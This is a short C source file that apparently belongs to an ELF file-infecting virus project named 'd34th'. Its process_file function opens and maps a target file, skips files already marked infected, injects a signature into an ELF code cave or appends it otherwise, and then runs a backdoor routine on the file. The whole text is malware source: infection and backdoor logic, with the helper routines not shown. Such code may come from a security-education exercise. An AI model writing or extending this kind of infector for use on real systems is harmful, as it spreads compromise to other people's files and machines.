#include "d34th.h"

static void try_generic_append(t_file *file)
{
	if (sign_generic_append(file))
		LOG("[!] Failed to append signature\n");
	else
		LOG("[+] Signature appended\n");
}

void process_file(t_backdoor *ctx, const char *path)
{
	t_file file;

	LOG("[*] Processing file '%s'\n", path);

	if (open_file(&file, path)) {
		LOG("[!] Failed to open file '%s'\n", path);
		return ;
	}
	if (map_file(&file)) {
		LOG("[!] Failed to map file '%s'\n", path);
		close_file(&file);
		return ;
	}

	if (is_file_infected(&file))
		LOG("[=] File already infected, skipped\n");
	else if (is_valid_elf(&file)) {
		LOG("[+] Valid ELF file detected\n");
		if (process_elf(&file)) {
			LOG("[*] No suitable code cave found, "
			    "falling back to generic append\n");
			try_generic_append(&file);
		} else
			LOG("[+] Signature injected into code cave\n");
	} else {
		LOG("[=] Non-ELF file, using generic append\n");
		try_generic_append(&file);
	}

	backdoor_run(ctx, &file);

	unmap_file(&file);
	close_file(&file);
}
